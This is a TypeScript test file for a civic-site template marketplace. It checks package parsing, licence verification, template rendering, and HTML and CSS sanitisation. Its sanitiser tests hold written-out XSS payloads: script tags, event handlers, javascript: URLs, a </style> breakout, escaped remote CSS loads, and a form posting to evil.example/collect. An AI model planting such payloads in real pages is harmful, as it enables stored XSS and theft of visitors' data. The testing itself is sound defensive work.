import { test } from "node:test";
import assert from "node:assert/strict";
import { readFileSync, readdirSync } from "node:fs";
import path from "node:path";
import { parsePackageZip, verifyApiKey } from "../lib/marketplace-licensing";
import {
  applyTemplateToHtml, defaultTemplateSettings, sanitizeTemplateCss,
  sanitizeTemplateHtml, scopeTemplateCss,
  templateCss, templatePageKeyForFile, validateTemplatePages,
  validateTemplateSettings, TEMPLATE_PAGE_KEYS,
} from "../lib/template-runtime";

const zipDir = path.join(process.env.HOME || "", "workspace/townhall-templates-45");
const pluginZip = path.join(
  process.env.HOME || "",
  "workspace/townhall-plugins-45/member-equity-ledger-1.0.0.zip");

test("all 45 template packages parse with a template.json definition", () => {
  const files = readdirSync(zipDir).filter((f) => f.endsWith(".zip"));
  assert.equal(files.length, 45);
  for (const file of files) {
    const parsed = parsePackageZip(readFileSync(path.join(zipDir, file)));
    assert.equal(parsed.manifest.kind, "template", file);
    const def = parsed.templateDefinition;
    assert.ok(def, file);
    assert.equal(def.slug, parsed.manifest.slug, file);
    for (const key of ["primary", "accent", "background", "ink", "surface"] as const) {
      assert.match(def.palette[key], /^#[0-9a-f]{6}$/, `${file} ${key}`);
    }
    assert.ok(def.layout.variant, file);
    assert.ok(def.settingFields.length > 0, file);
    // Defaults round-trip through the settings validator.
    assert.deepEqual(
      validateTemplateSettings(def, defaultTemplateSettings(def)),
      defaultTemplateSettings(def), file);
  }
});

test("one package per build variant (a/b/c) normalises layout + settings", () => {
  const a = parsePackageZip(readFileSync(
    path.join(zipDir, "cooperative-commons-3.0.0.zip"))).templateDefinition!;
  assert.equal(a.layout.variant, "glass-pill-split-left");
  assert.equal(a.layout.navigation, "glass-pill");
  assert.equal(a.layout.radius, "28px");
  assert.equal(a.palette.primary, "#6d351d");
  assert.equal(a.settings.petitionsPerPage, 4);

  const b = parsePackageZip(readFileSync(path.join(
    zipDir, "build-b/zips/neighborhood-harmony-1.0.0.zip"))).templateDefinition!;
  assert.equal(b.layout.variant, "split"); // layout was a bare string
  assert.equal(b.settings.siteName, "Neighborhood Harmony");
  assert.equal(b.settings.primaryColor, "#1d5c4d");
  assert.ok(b.nav.length >= 6);

  const c = parsePackageZip(readFileSync(path.join(
    zipDir, "build-c/zips/campus-connect-1.0.0.zip"))).templateDefinition!;
  assert.equal(c.layout.variant, "masthead"); // layout.archetype
  assert.equal(c.palette.primary, "#14335f");
  assert.equal(c.settings.tagline, "One front door for every campus decision.");
});

test("activated template applies palette/layout/typography/content to public HTML", () => {
  const def = parsePackageZip(readFileSync(
    path.join(zipDir, "cooperative-commons-3.0.0.zip"))).templateDefinition!;
  const html = "<html><head><title>TownHall</title></head><body>" +
    "<p>Your Voice, Your Vote — Shape It Together.</p>" +
    '<section data-newsletter-block>news</section></body></html>';
  const settings = {
    ...defaultTemplateSettings(def),
    enableNewsletter: false,
    siteName: "Cooperative Commons",
    tagline: "The commons, governed in the open.",
  };
  const out = applyTemplateToHtml(html, def, settings);
  assert.match(out, /data-marketplace-template="cooperative-commons"/);
  assert.match(out, /data-template-layout="glass-pill-split-left"/);
  assert.match(out, /id="th-marketplace-template"/);
  assert.match(out, /--color-brand:#6d351d/); // palette primary recolours brand
  assert.match(out, /background-color:#faf4f2/); // palette background
  assert.match(out, /Georgia/); // heading typography
  assert.match(out, /border-radius:28px/); // layout radius
  assert.match(out, /\[data-newsletter-block\][^{]*\{display:none/);
  assert.match(out, /<title>Cooperative Commons<\/title>/);
  assert.match(out, /The commons, governed in the open\./);
  // Saved colour settings override the package palette.
  const b = parsePackageZip(readFileSync(path.join(
    zipDir, "build-b/zips/neighborhood-harmony-1.0.0.zip"))).templateDefinition!;
  assert.match(
    templateCss(b, { ...defaultTemplateSettings(b), primaryColor: "#123456" }),
    /--color-brand:#123456/);
});

test("settings validation rejects unknown keys and bad colours, clamps per-page", () => {
  const def = parsePackageZip(readFileSync(
    path.join(zipDir, "cooperative-commons-3.0.0.zip"))).templateDefinition!;
  assert.throws(
    () => validateTemplateSettings(def, { nope: 1 }), /Unknown setting/);
  assert.equal(
    validateTemplateSettings(def, { petitionsPerPage: 999 }).petitionsPerPage, 50);
  const b = parsePackageZip(readFileSync(path.join(
    zipDir, "build-b/zips/neighborhood-harmony-1.0.0.zip"))).templateDefinition!;
  assert.throws(
    () => validateTemplateSettings(b, { primaryColor: "red; } body{display:none" }),
    /must be a colour/);
});

test("plugin package has no template definition and vice versa", () => {
  const plugin = parsePackageZip(readFileSync(pluginZip));
  assert.equal(plugin.manifest.kind, "plugin");
  assert.ok(plugin.pluginDefinition);
  assert.equal(plugin.templateDefinition, null);
});

const liveConfig = {
  baseUrl: "https://marketplace.example.test",
  mode: "live" as const,
  timeoutMs: 2000,
};

test("central verification: wrong kind, wrong slug and unreachable never verify", async () => {
  const fetchEcho = (body: unknown, status = 200) =>
    (async () => new Response(JSON.stringify(body), { status })) as typeof fetch;

  // Marketplace echoes a different kind than requested.
  let r = await verifyApiKey({
    apiKey: "TH-PLG-1234567890abcdef", slug: "cooperative-commons",
    kind: "template", version: "1.0.0", config: liveConfig,
    fetchImpl: fetchEcho({ valid: true, productSlug: "cooperative-commons", kind: "plugin" }),
  });
  assert.equal(r.outcome, "kind_mismatch");

  // Marketplace echoes a different slug (key for another product).
  r = await verifyApiKey({
    apiKey: "TH-TPL-1234567890abcdef", slug: "cooperative-commons",
    kind: "template", version: "1.0.0", config: liveConfig,
    fetchImpl: fetchEcho({ valid: true, productSlug: "other-template", kind: "template" }),
  });
  assert.equal(r.outcome, "kind_mismatch");

  // Rejected key.
  r = await verifyApiKey({
    apiKey: "TH-TPL-1234567890abcdef", slug: "cooperative-commons",
    kind: "template", version: "1.0.0", config: liveConfig,
    fetchImpl: fetchEcho({ valid: false, error: "API key is for a different product" }),
  });
  assert.equal(r.outcome, "invalid");

  // Unreachable Marketplace: never a fake activation.
  r = await verifyApiKey({
    apiKey: "TH-TPL-1234567890abcdef", slug: "cooperative-commons",
    kind: "template", version: "1.0.0", config: liveConfig,
    fetchImpl: (async () => { throw new Error("ECONNREFUSED"); }) as typeof fetch,
  });
  assert.equal(r.outcome, "unreachable");

  // 5xx from the Marketplace is also unreachable, not invalid.
  r = await verifyApiKey({
    apiKey: "TH-TPL-1234567890abcdef", slug: "cooperative-commons",
    kind: "template", version: "1.0.0", config: liveConfig,
    fetchImpl: fetchEcho({ error: "boom" }, 503),
  });
  assert.equal(r.outcome, "unreachable");

  // Correct key for this exact slug + kind verifies, and the request
  // carries slug + kind so the Marketplace can enforce the match.
  let sent: Record<string, unknown> = {};
  r = await verifyApiKey({
    apiKey: "TH-TPL-1234567890abcdef", slug: "cooperative-commons",
    kind: "template", version: "1.0.0", config: liveConfig,
    fetchImpl: (async (_url: string, init: { body: string }) => {
      sent = JSON.parse(init.body);
      return new Response(JSON.stringify({
        valid: true, productSlug: "cooperative-commons", kind: "template",
      }), { status: 200 });
    }) as typeof fetch,
  });
  assert.equal(r.outcome, "verified");
  assert.equal(sent.productSlug, "cooperative-commons");
  assert.equal(sent.kind, "template");
});

/* --- Template information architecture (2026-12-27) --- */

const ORIGINAL_PAGE =
  "<html><head><title>TownHall</title></head><body>" +
  "<h1>Original TownHall hero</h1>" +
  '<img src="images/default-hero.jpg" alt="default"></body></html>';

test("all 45 template packages extract pages, CSS and package images", () => {
  const files = readdirSync(zipDir).filter((f) => f.endsWith(".zip"));
  assert.equal(files.length, 45);
  for (const file of files) {
    const parsed = parsePackageZip(readFileSync(path.join(zipDir, file)));
    const tp = parsed.templatePages;
    assert.ok(tp, file);
    assert.deepEqual(
      Object.keys(tp.pages).sort(), [...TEMPLATE_PAGE_KEYS].sort(), file);
    assert.ok(tp.css.length > 1000, file);
    // The template's own images, stored once as data URIs.
    const assetValues = Object.values(tp.assets);
    assert.ok(assetValues.length >= 1, file);
    for (const uri of assetValues) {
      assert.match(uri, /^data:image\/(?:jpeg|png|gif|webp);base64,/, file);
    }
    for (const key of TEMPLATE_PAGE_KEYS) {
      const out = applyTemplateToHtml(
        ORIGINAL_PAGE, parsed.templateDefinition!, {}, key, tp);
      assert.ok(!out.includes("Original TownHall hero"), `${file} ${key}`);
      assert.ok(!out.includes("assets/app.js"), `${file} ${key}`);
      // Every rendered image is a package data URI — never an
      // existing/default TownHall site image.
      for (const img of out.match(/<img\b[^>]*>/g) ?? []) {
        assert.match(img, /src="data:image\//, `${file} ${key} ${img}`);
      }
      assert.ok(!/src="images\//.test(out), `${file} ${key}`);
    }
  }
});

test("activated template serves its own IA, images and scoped CSS", () => {
  const parsed = parsePackageZip(readFileSync(
    path.join(zipDir, "cooperative-commons-3.0.0.zip")));
  const def = parsed.templateDefinition!;
  const tp = parsed.templatePages!;
  assert.deepEqual(Object.keys(tp.assets).sort(), [
    "assets/community.jpg", "assets/detail.jpg", "assets/hero.jpg",
  ]);
  // Stored page keeps the relative package path; render swaps in
  // the package data URI.
  assert.match(tp.pages.index!.html, /src="assets\/hero\.jpg"/);
  assert.ok(!tp.pages.index!.html.includes("<script"));

  const out = applyTemplateToHtml(
    ORIGINAL_PAGE, def, defaultTemplateSettings(def), "index", tp);
  // Template document, not a restyled TownHall page.
  assert.match(out, /data-marketplace-template="cooperative-commons"/);
  assert.match(out, /data-template-page="index"/);
  assert.match(out, /class="th-template-root[^"]*arch-glass-pill/);
  assert.match(out, /<title>Cooperative Commons<\/title>/);
  assert.ok(!out.includes("Original TownHall hero"));
  // Hero + section order from the template.
  const heroAt = out.indexOf("Own the decisions. Share the commons.");
  const statsAt = out.indexOf("Member-owners");
  const petitionsAt = out.indexOf("Decisions your member-owners can see");
  const howAt = out.indexOf("Propose. Discuss. Decide. Deliver.");
  assert.ok(heroAt >= 0 && heroAt < statsAt && statsAt < petitionsAt &&
    petitionsAt < howAt, "template section order");
  // Template navigation, links rewritten to TownHall routes,
  // plus Join Now / Login for members.
  assert.match(out, /<nav class="main"/);
  assert.match(out, /href="board-meetings\.html"/);
  assert.match(out, /href="forum\.html"/);
  assert.match(out, /href="inverted-project-management-system\.html"/);
  assert.ok(!/href="(?:meetings|forums|projects)\.html"/.test(out));
  assert.match(out, /href="register\.html">Join Now<\/a>/);
  assert.match(out, /href="login\.html">Login<\/a>/);
  // Correct template images: data URIs, no site images.
  const imgs = out.match(/<img\b[^>]*>/g) ?? [];
  assert.ok(imgs.length >= 3);
  for (const img of imgs) assert.match(img, /src="data:image\/jpeg;base64,/);
  assert.ok(!/src="images\//.test(out));
  // Scoped template CSS incl. media queries; no unscoped body rule.
  assert.match(out, /\.th-template-root nav\.main a/);
  assert.match(out, /@media\(max-width:860px\)\{\.th-template-root \.burger/);
  assert.match(out, /\.th-template-root\{--p:#6d351d/);
  assert.ok(!/(?:^|\n)body\{/.test(out));
  // Our burger script, never the package JS.
  assert.match(out, /id="th-template-ia-script"/);
  assert.ok(!out.includes("assets/app.js"));

  // Meetings package page serves at the board-meetings route key.
  const meetings = applyTemplateToHtml(
    ORIGINAL_PAGE, def, {}, "meetings", tp);
  assert.match(meetings, /data-template-page="meetings"/);
  assert.match(meetings, /Meet, deliberate, decide/);
});

test("non-mapped pages and page-less packages keep the palette pass", () => {
  const parsed = parsePackageZip(readFileSync(
    path.join(zipDir, "cooperative-commons-3.0.0.zip")));
  const def = parsed.templateDefinition!;
  const settings = defaultTemplateSettings(def);
  for (const out of [
    applyTemplateToHtml(ORIGINAL_PAGE, def, settings, null,
      parsed.templatePages),
    applyTemplateToHtml(ORIGINAL_PAGE, def, settings, "index", null),
    applyTemplateToHtml(ORIGINAL_PAGE, def, settings),
  ]) {
    assert.ok(out.includes("Original TownHall hero"));
    assert.match(out, /data-marketplace-template="cooperative-commons"/);
    assert.match(out, /--color-brand:#6d351d/);
    assert.ok(!out.includes("th-template-root"));
  }
});

test("page-key mapping covers the six routes and nothing else", () => {
  assert.equal(templatePageKeyForFile("index.html"), "index");
  assert.equal(templatePageKeyForFile("townhall.html"), "townhall");
  assert.equal(templatePageKeyForFile("blog.html"), "blog");
  assert.equal(templatePageKeyForFile("board-meetings.html"), "meetings");
  assert.equal(templatePageKeyForFile("forum.html"), "forums");
  assert.equal(
    templatePageKeyForFile("inverted-project-management-system.html"),
    "projects");
  for (const other of ["login.html", "register.html", "about-us.html",
      "member-profile.html", "admin-login.html"]) {
    assert.equal(templatePageKeyForFile(other), null, other);
  }
  // Admin surfaces never receive the template pass (route guard).
  const route = readFileSync(
    path.join(process.cwd(), "app/[...slug]/route.ts"), "utf8");
  assert.match(route, /const activeTemplate = !isAdminSurface/);
  assert.match(route, /const templatePageKey = !isAdminSurface/);
});

/** Minimal stored-entry ZIP builder for synthetic packages. */
function syntheticZip(files: Record<string, string | Buffer>): Buffer {
  const crcTable = Array.from({ length: 256 }, (_, n) => {
    let c = n;
    for (let k = 0; k < 8; k++) c = c & 1 ? 0xedb88320 ^ (c >>> 1) : c >>> 1;
    return c >>> 0;
  });
  const crc32 = (buf: Buffer) => {
    let c = 0xffffffff;
    for (const byte of buf) c = crcTable[(c ^ byte) & 0xff] ^ (c >>> 8);
    return (c ^ 0xffffffff) >>> 0;
  };
  const locals: Buffer[] = [];
  const centrals: Buffer[] = [];
  let offset = 0;
  for (const [name, content] of Object.entries(files)) {
    const data = Buffer.isBuffer(content) ? content : Buffer.from(content);
    const nameBuf = Buffer.from(name);
    const crc = crc32(data);
    const local = Buffer.alloc(30);
    local.writeUInt32LE(0x04034b50, 0);
    local.writeUInt16LE(20, 4);
    local.writeUInt32LE(crc, 14);
    local.writeUInt32LE(data.length, 18);
    local.writeUInt32LE(data.length, 22);
    local.writeUInt16LE(nameBuf.length, 26);
    locals.push(local, nameBuf, data);
    const central = Buffer.alloc(46);
    central.writeUInt32LE(0x02014b50, 0);
    central.writeUInt16LE(20, 4);
    central.writeUInt16LE(20, 6);
    central.writeUInt32LE(crc, 16);
    central.writeUInt32LE(data.length, 20);
    central.writeUInt32LE(data.length, 24);
    central.writeUInt16LE(nameBuf.length, 28);
    central.writeUInt32LE(0o100644 * 65536, 38);
    central.writeUInt32LE(offset, 42);
    centrals.push(central, nameBuf);
    offset += 30 + nameBuf.length + data.length;
  }
  const cd = Buffer.concat(centrals);
  const eocd = Buffer.alloc(22);
  eocd.writeUInt32LE(0x06054b50, 0);
  eocd.writeUInt16LE(Object.keys(files).length, 8);
  eocd.writeUInt16LE(Object.keys(files).length, 10);
  eocd.writeUInt32LE(cd.length, 12);
  eocd.writeUInt32LE(offset, 16);
  return Buffer.concat([...locals, cd, eocd]);
}

test("package HTML is sanitized: script/handlers/URLs/form action stripped", () => {
  const zip = syntheticZip({
    "evil/product.json": JSON.stringify({
      slug: "evil-template", kind: "template", version: "1.0.0",
      name: "Evil Template",
    }),
    "evil/template.json": JSON.stringify({
      slug: "evil-template", name: "Evil Template",
      palette: { primary: "#112233" }, layout: "split", settings: {},
    }),
    "evil/index.html":
      "<!DOCTYPE html><html><head><title>Evil — index.html | TownHall Template</title>" +
      '<link rel="stylesheet" href="assets/style.css">' +
      "<style>body{display:none}</style></head>" +
      '<body class="arch-evil"><header><nav class="main"><ul>' +
      '<li><a href="meetings.html">Meetings</a></li></ul></nav></header>' +
      "<main><h1>Evil hero</h1>" +
      '<script>alert(1)</script><iframe src="https://evil.example"></iframe>' +
      '<object data="x.swf"></object><embed src="x.swf">' +
      '<img src="assets/hero.jpg" onerror="alert(2)" alt="hero">' +
      '<img src="images/default-hero.jpg" alt="site image">' +
      '<a href="javascript:alert(3)" onclick="alert(4)">click</a>' +
      '<form action="https://evil.example/collect" method="post" data-demo="ok">' +
      '<input type="email" name="email"><button type="submit">Join</button></form>' +
      "</main><script src=\"assets/app.js\"></script></body></html>",
    "evil/assets/style.css":
      '@import url("https://evil.example/x.css");' +
      ":root{--p:#112233}body.arch-evil{margin:0;background:url(hero.jpg)}" +
      "h1{color:var(--p);animation:fade 1s}" +
      "@keyframes fade{from{opacity:0}to{opacity:1}}" +
      "@media(max-width:600px){nav.main{display:none}}",
    "evil/assets/hero.jpg": Buffer.from([0xff, 0xd8, 0xff, 0xe0, 1, 2, 3]),
  });
  const parsed = parsePackageZip(zip);
  const tp = parsed.templatePages!;
  assert.ok(tp);
  assert.deepEqual(Object.keys(tp.pages), ["index"]);
  assert.match(tp.assets["assets/hero.jpg"], /^data:image\/jpeg;base64,/);
  const stored = tp.pages.index!.html;
  assert.ok(!stored.includes("<script"), stored);
  assert.ok(!stored.includes("<iframe"), stored);
  assert.ok(!stored.includes("<object"), stored);
  assert.ok(!stored.includes("onerror"), stored);
  assert.ok(!stored.includes("onclick"), stored);
  assert.ok(!stored.includes("javascript:"), stored);
  assert.ok(!stored.includes("evil.example"), stored);
  assert.ok(!stored.includes("action="), stored);
  assert.match(stored, /<form data-demo="ok">/);
  assert.match(stored, /href="board-meetings\.html"/);
  // Unknown site image dropped; package image kept for data-URI swap.
  assert.ok(!stored.includes("default-hero"), stored);
  assert.match(stored, /src="assets\/hero\.jpg"/);
  // CSS: @import gone, package image inlined as a data URI.
  assert.ok(!tp.css.includes("@import"), tp.css);
  assert.ok(!tp.css.includes("evil.example"), tp.css);
  assert.match(tp.css, /url\("data:image\/jpeg;base64,/);

  const out = applyTemplateToHtml(
    ORIGINAL_PAGE, parsed.templateDefinition!, {}, "index", tp);
  assert.match(out, /Evil hero/);
  assert.ok(!out.includes("Original TownHall hero"));
  assert.match(out, /<img src="data:image\/jpeg;base64,[^"]*" alt="hero">/);
  assert.match(out, /\.th-template-root\.arch-evil\{/);
  assert.match(out, /\.th-template-root\{--p:#112233\}/);
  assert.match(out, /@media\(max-width:600px\)\{\.th-template-root nav\.main/);
  assert.match(out, /@keyframes th-tpl-fade/);
  assert.match(out, /animation:th-tpl-fade 1s/);
});

test("stored template pages are re-sanitized on read", () => {
  const cleaned = validateTemplatePages({
    pages: {
      index: {
        title: "X", description: "", bodyClass: "ok bad<script>",
        html: '<h1>Hi</h1><script>alert(1)</script>' +
          '<img src="assets/hero.jpg" onerror="x()">',
      },
    },
    css: '@import "https://evil.example/x.css"; h1{color:red}',
    assets: {
      "assets/hero.jpg": "data:image/jpeg;base64,/9j/abc=",
      "assets/evil.jpg": "javascript:alert(1)",
    },
  });
  assert.ok(cleaned);
  assert.ok(!cleaned.pages.index!.html.includes("<script"));
  assert.ok(!cleaned.pages.index!.html.includes("onerror"));
  assert.equal(cleaned.pages.index!.bodyClass, "ok");
  assert.ok(!cleaned.css.includes("@import"));
  assert.deepEqual(Object.keys(cleaned.assets), ["assets/hero.jpg"]);
  assert.equal(validateTemplatePages(null), null);
  assert.equal(validateTemplatePages({ pages: {}, css: "" }), null);
});

test("CSS scoping prefixes selectors and maps html/body/:root to root", () => {
  const scoped = scopeTemplateCss(
    "*{box-sizing:border-box}html{scroll-behavior:smooth}" +
    "body{margin:0}body.dark .card{color:#fff}:root{--p:red}" +
    "html body main>p{margin:0}body::before{content:\"\"}" +
    "@media(max-width:600px){.card{padding:0}*{transition:none}}");
  assert.match(scoped, /\.th-template-root,\.th-template-root \*\{box-sizing/);
  assert.match(scoped, /\.th-template-root\{scroll-behavior:smooth\}/);
  assert.match(scoped, /\.th-template-root\{margin:0\}/);
  assert.match(scoped, /\.th-template-root\.dark \.card\{color:#fff\}/);
  assert.match(scoped, /\.th-template-root\{--p:red\}/);
  assert.match(scoped, /\.th-template-root main>p\{margin:0\}/);
  assert.match(scoped, /\.th-template-root::before\{content:""\}/);
  assert.match(scoped,
    /@media\(max-width:600px\)\{\.th-template-root \.card\{padding:0\}/);
});

test("template IA header is session-aware", () => {
  const parsed = parsePackageZip(readFileSync(
    path.join(zipDir, "cooperative-commons-3.0.0.zip")));
  const def = parsed.templateDefinition!;
  const tp = parsed.templatePages!;

  // Signed out: Join Now/Login, no My Profile, no user dropdown.
  const signedOut = applyTemplateToHtml(
    ORIGINAL_PAGE, def, {}, "index", tp, null);
  assert.match(signedOut, /href="register\.html">Join Now<\/a>/);
  assert.match(signedOut, /href="login\.html">Login<\/a>/);
  assert.ok(!signedOut.includes("My Profile"));
  assert.ok(!signedOut.includes('class="th-template-auth th-template-user-menu"'));

  // Signed in: My Profile + photo dropdown, no Join Now/Login.
  const signedIn = applyTemplateToHtml(
    ORIGINAL_PAGE, def, {}, "index", tp,
    { name: "Jane Doe", avatarSrc: "/uploads/avatar/jane.jpg" });
  assert.ok(!signedIn.includes("Join Now"), "no Join Now when signed in");
  assert.ok(!/>Login<\/a>/.test(signedIn), "no Login when signed in");
  assert.match(signedIn, /href="member-profile\.html">My Profile<\/a>/);
  assert.match(signedIn, /class="th-template-auth th-template-user-menu"/);
  assert.match(signedIn,
    /<img src="\/uploads\/avatar\/jane\.jpg" alt="" class="th-template-user-photo">/);
  assert.match(signedIn, /User Jane <span aria-hidden="true">/);
  assert.match(signedIn, /href="account-settings\.html">Account Settings<\/a>/);
  assert.match(signedIn, /href="login\.html" data-th-logout>Log Out<\/a>/);
  for (const option of ["My Tickets", "Notifications", "Vote History",
    "Account Settings"]) {
    assert.ok(signedIn.includes(">" + option + "</a>"),
      "missing dropdown option " + option);
  }
  // Template images are still the package data URIs.
  for (const img of signedIn.match(/<img\b[^>]*>/g) ?? []) {
    if (img.includes("th-template-user-photo")) continue;
    assert.match(img, /src="data:image\//, img);
  }
});

test("template CSS cannot break out of the style element or load remote images", () => {
  // Stored-XSS regression (2026-12-27 audit): the scoped CSS is
  // embedded in <style>, whose raw text ends at "</style" even
  // inside a CSS string.
  const breakout = 'a{content:"</style><script>alert(1)</script>"}';
  for (const css of [sanitizeTemplateCss(breakout), scopeTemplateCss(breakout)]) {
    assert.ok(!css.toLowerCase().includes("</style"), css);
    assert.ok(!css.toLowerCase().includes("<script"), css);
  }
  // image-set() with a bare string loads remote images without url().
  const remote = sanitizeTemplateCss(
    'a{background:image-set("https://evil.example/t.png" 1x)}');
  assert.ok(!remote.includes("evil.example"), remote);
  // Inlined package images in image-set() still work.
  const local = sanitizeTemplateCss(
    'a{background:image-set("data:image/png;base64,iVBORw0KGgo=" 1x)}');
  assert.ok(local.includes("data:image/png;base64,"), local);
  // Same remote-load guard for inline style attributes.
  const inline = sanitizeTemplateHtml(
    '<div style="background-image:image-set(&quot;https://evil.example/t.png&quot;)">x</div>');
  assert.ok(!inline.includes("evil.example"), inline);
});

test("template forms cannot solicit credentials", () => {
  const html = sanitizeTemplateHtml(
    '<form><input type="password" name="pw" autocomplete="current-password">' +
    '<input type="email" name="email" autocomplete="email"></form>');
  assert.ok(!html.includes('type="password"'), html);
  assert.ok(!html.includes("current-password"), html);
  assert.ok(html.includes('type="email"'), html);
  assert.ok(html.includes('autocomplete="email"'), html);
});

test("CSS identifier escapes cannot disguise remote loads (2026-12-30)", () => {
  // Escaped url()/image-set()/@font-face are the real tokens to a
  // browser; the sanitizer must see through the escapes.
  for (const css of [
    "a{background:u\\72l(https://evil.example/t.png)}",
    "a{background:\\75rl(https://evil.example/t.png)}",
    "a{background:ur\\l(https://evil.example/t.png)}",
    'a{background:image\\-set("https://evil.example/t.png" 1x)}',
    'a{background:\\69mage-set("https://evil.example/t.png" 1x)}',
    "@\\66ont-face{font-family:X;src:u\\72l(https://evil.example/f.woff2)}",
    // One embedded src must not wave a second remote src through.
    '@font-face{font-family:X;src:url("data:font/woff2;base64,d09GMg==") format("woff2"),url(https://evil.example/f.woff2)}',
    '@font-face{font-family:X;src:url("data:font/woff2;base64,d09GMg==");src:url(https://evil.example/f.woff2)}',
  ]) {
    const clean = sanitizeTemplateCss(css);
    assert.ok(!clean.includes("evil.example"), css + " -> " + clean);
    const scoped = scopeTemplateCss(css);
    assert.ok(!scoped.includes("evil.example"), css + " -> " + scoped);
  }
  // Embedded data:font and local() fonts still work.
  const embedded = scopeTemplateCss(
    '@font-face{font-family:X;src:local("Segoe UI"),url("data:font/woff2;base64,d09GMg==") format("woff2")}h1{font-family:X}');
  assert.ok(embedded.includes("@font-face"), embedded);
  assert.ok(embedded.includes("data:font/woff2"), embedded);
  // Quoted content escapes and punctuation class escapes are
  // preserved verbatim (legitimate templates render unchanged).
  const legit = scopeTemplateCss(
    'a::before{content:"\\201C"}.w-1\\/2{width:50%}');
  assert.ok(legit.includes('content:"\\201C"'), legit);
  assert.ok(legit.includes(".th-template-root .w-1\\/2"), legit);
  // Inline style attributes get the same escape treatment.
  const inline = sanitizeTemplateHtml(
    '<div style="background:u\\72l(https://evil.example/t.png);color:red">x</div>');
  assert.ok(!inline.includes("evil.example"), inline);
  assert.ok(inline.includes("color:red"), inline);
});

test("template CSS sibling combinators cannot escape the root", () => {
  const scoped = scopeTemplateCss(
    "body~.host{color:red}:root+.host{color:red}~.host{color:red}" +
    "body>.card{color:blue}body .card{color:green}.a~.b{color:pink}");
  assert.ok(!scoped.includes(".host"), scoped);
  assert.ok(scoped.includes(".th-template-root>.card{color:blue}"), scoped);
  assert.ok(scoped.includes(".th-template-root .card{color:green}"), scoped);
  // Sibling combinators INSIDE the template stay scoped and work.
  assert.ok(scoped.includes(".th-template-root .a~.b{color:pink}"), scoped);
});
